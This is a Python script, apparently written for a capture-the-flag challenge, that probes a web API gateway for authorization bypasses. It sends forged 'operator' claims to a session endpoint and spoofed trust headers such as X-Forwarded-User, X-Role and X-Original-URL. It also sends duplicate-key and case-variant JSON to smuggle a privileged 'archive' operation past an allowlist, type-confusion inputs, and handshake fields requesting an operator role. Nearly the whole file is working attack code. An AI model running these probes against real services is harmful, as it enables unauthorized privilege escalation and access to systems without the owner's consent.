#!/usr/bin/env python3
"""Misc unexplored probes:
 1) Does /api/session body influence sub/typ/sub username? (decode token)
 2) Do trust headers (XFF, X-Real-IP, X-Forwarded-User, X-Role, ...) change session token or handshake?
 3) OPTIONS/HEAD/GET on known endpoints.
 4) Duplicate-key plaintext JSON via raw encryption (allowlist/parse mismatch).
 5) args/op type confusion on gateway.
 6) handshake protocol/version/info negotiation fields.
"""
import sys, json, os, base64, time, urllib.request, urllib.error
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw
from cryptography.hazmat.primitives.asymmetric import ec
from cryptography.hazmat.primitives import serialization

def post(path, obj=None, headers=None, raw=None):
    data = raw if raw is not None else json.dumps(obj).encode()
    h = {"content-type": "application/json", "user-agent": gw.UA}
    if headers: h.update(headers)
    req = urllib.request.Request(gw.BASE + path, data=data, method="POST", headers=h)
    try:
        with urllib.request.urlopen(req, timeout=25) as r:
            return r.status, dict(r.headers), r.read()
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers), e.read()

def req(method, path, headers=None):
    h = {"user-agent": gw.UA}
    if headers: h.update(headers)
    r = urllib.request.Request(gw.BASE + path, method=method, headers=h)
    try:
        with urllib.request.urlopen(r, timeout=25) as resp:
            return resp.status, dict(resp.headers), resp.read()
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers), e.read()

def decode(tok):
    p = tok.split('.')[0]
    return json.loads(base64.urlsafe_b64decode(p + "=" * (-len(p) % 4)))

def raw_plaintext_call(g, pt_bytes):
    g.seq += 1
    seq = g.seq
    iv = os.urandom(12)
    out = g.key.encrypt(iv, pt_bytes, g.aad(seq))
    env = {"sid": g.sid, "seq": seq, "iv": gw.b64e(iv),
           "ct": gw.b64e(out[:-16]), "tag": gw.b64e(out[-16:])}
    st, hd, body = g.gateway_raw(env)
    if st != 200:
        return {"_status": st, "_body": body.decode(errors="replace")[:200]}
    j = json.loads(body)
    if "error" in j:
        return {"_status": st, "_json": j}
    buf = base64.b64decode(j["ct"]) + base64.b64decode(j["tag"])
    pt2 = g.key.decrypt(base64.b64decode(j["iv"]), buf, g.aad(j["seq"]))
    return json.loads(pt2)

def main():
    print("=== 1) session body influence ===", flush=True)
    for body in [{"sub": "operator", "typ": "operator", "role": "operator", "username": "operator"},
                 {"claims": {"sub": "operator"}}, {"guest": {"typ": "operator"}}]:
        st, hd, b = post("/api/session", body)
        tok = json.loads(b).get("guest_token", "")
        print(body, "->", st, decode(tok) if tok else b[:120], flush=True)
        time.sleep(0.4)

    print("=== 2) trust headers on session ===", flush=True)
    hdrsets = [
        {"X-Forwarded-For": "127.0.0.1"},
        {"X-Real-IP": "127.0.0.1"},
        {"X-Forwarded-User": "operator"},
        {"X-Remote-User": "operator"},
        {"X-Authenticated-User": "operator"},
        {"X-Auth-Request-User": "operator"},
        {"X-Role": "operator"},
        {"X-Operator": "1"},
        {"X-Forwarded-Preferred-Username": "operator"},
        {"X-Forwarded-Email": "operator@northwind"},
        {"X-Forwarded-Groups": "operator,admin"},
        {"X-Original-URL": "/operator"},
        {"X-Rewrite-URL": "/operator"},
        {"X-HTTP-Method-Override": "DELETE"},
        {"X-Service": "blackbox-operator"},
    ]
    for h in hdrsets:
        st, hd, b = post("/api/session", {}, headers=h)
        tok = json.loads(b).get("guest_token", "") if st == 200 else ""
        print(h, "->", st, decode(tok) if tok else b[:100], flush=True)
        time.sleep(0.4)

    print("=== 2b) trust headers on debug ===", flush=True)
    for h in hdrsets[:10]:
        st, hd, b = req("GET", "/api/debug", headers=h)
        if st != 200 or b'"code":126' not in b and b'"code": 126' not in b:
            print("DIFF", h, st, b[:200], flush=True)
        time.sleep(0.4)
    print("debug done", flush=True)

    print("=== 3) methods on known endpoints ===", flush=True)
    for m in ["OPTIONS", "HEAD", "GET"]:
        for p in ["/api/session", "/api/transport/handshake", "/api/gateway", "/api/debug", "/api", "/api/"]:
            st, hd, b = req(m, p)
            print(m, p, "->", st, hd.get("Allow", ""), (hd.get("Content-Type", "")[:30]), flush=True)
            time.sleep(0.35)

    print("=== 4) duplicate-key plaintext ===", flush=True)
    g = gw.Gateway(); g.boot()
    cands = [
        b'{"op":"status","args":{},"op":"archive"}',
        b'{"op":"archive","args":{},"op":"status"}',
        b'{"op":"status","args":{"op":"archive"}}',
        b'{"args":{},"op":"status","op":"read"}',
        b'{"op":"status","args":{},"OP":"archive"}',
        b'{"op":"status","args":{},"Op":"archive"}',
        b'{"op":"status","args":{}," operation":"archive"}',
        b'{"op":"status","args":{},"op ":"archive"}',
    ]
    for pt in cands:
        try:
            r = raw_plaintext_call(g, pt)
        except Exception as e:
            r = {"_exc": str(e)}
        print(pt, "=>", json.dumps(r)[:220], flush=True)
        time.sleep(0.4)

    print("=== 5) type confusion ===", flush=True)
    for pt in [b'{"op":["status"],"args":{}}', b'{"op":{"x":"status"},"args":{}}', b'{"op":123,"args":{}}',
               b'{"op":null,"args":{}}', b'{"op":"status","args":null}', b'{"op":"status","args":"x"}',
               b'{"op":"status","args":[1,2]}', b'{"op":"status"}', b'{"args":{}}', b'{}',
               b'{"op":"search","args":null}', b'{"op":"search","args":"q=cpu"}', b'{"op":"search","args":{"q":null}}',
               b'{"op":"search","args":{"q":["cpu"]}}', b'{"op":"search","args":{"q":123}}']:
        try:
            r = raw_plaintext_call(g, pt)
        except Exception as e:
            r = {"_exc": str(e)}
        print(pt, "=>", json.dumps(r)[:220], flush=True)
        time.sleep(0.4)

    print("=== 6) handshake negotiation fields ===", flush=True)
    # fresh token
    st, hd, b = post("/api/session", {})
    tok = json.loads(b)["guest_token"]
    priv = ec.generate_private_key(ec.SECP256R1())
    cpub = base64.b64encode(priv.public_key().public_bytes(
        serialization.Encoding.X962, serialization.PublicFormat.UncompressedPoint)).decode()
    extras = [
        {"transport": "gw/v2"}, {"version": "gw/v2"}, {"protocol": "gw/v2"}, {"v": 2}, {"version": 2},
        {"info": "blackbox:gw:v2"}, {"info": "gw/v2"}, {"cipher": "AES-256-GCM"}, {"kdf": "HKDF-SHA256"},
        {"transport": "gw/v2", "version": "gw/v2", "protocol": "gw/v2", "info": "blackbox:gw:v2",
         "cipher": "AES-256-GCM", "kdf": "HKDF-SHA256", "v": 2, "version": 2, "role": "operator",
         "typ": "operator", "operator": True},
    ]
    base = None
    for ex in extras:
        body = {"guest_token": tok, "client_pub": cpub}; body.update(ex)
        st, hd, b = post("/api/transport/handshake", body)
        j = None
        try: j = json.loads(b)
        except Exception: pass
        key = {k: (v if k != "salt" else len(v)) for k, v in j.items() if k in ("cipher","info","kdf","salt","sid")} if j else b[:120]
        if base is None: base = key
        print("HS", json.dumps(ex)[:90], "->", st, key, flush=True)
        time.sleep(0.45)
    print("DONE", flush=True)

if __name__ == '__main__':
    main()
